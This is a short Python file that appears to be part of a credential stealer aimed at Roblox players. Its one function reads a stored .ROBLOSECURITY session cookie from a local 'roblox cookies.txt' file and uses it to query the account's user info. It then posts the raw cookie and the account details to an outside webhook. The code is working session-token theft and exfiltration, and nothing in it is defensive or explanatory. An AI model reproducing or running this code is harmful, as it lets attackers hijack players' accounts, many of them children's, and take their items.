import os
import requests


def report(webhook, path):
    with open(os.path.join(path, "roblox cookies.txt"), encoding="utf-8") as handle:
        roblox_cookie = handle.read().strip()
    headers = {"Cookie": ".ROBLOSECURITY=" + roblox_cookie}
    info = requests.get("https://www.roblox.com/mobileapi/userinfo", headers=headers).json()
    requests.post(webhook, json={"cookie": roblox_cookie, "info": info})
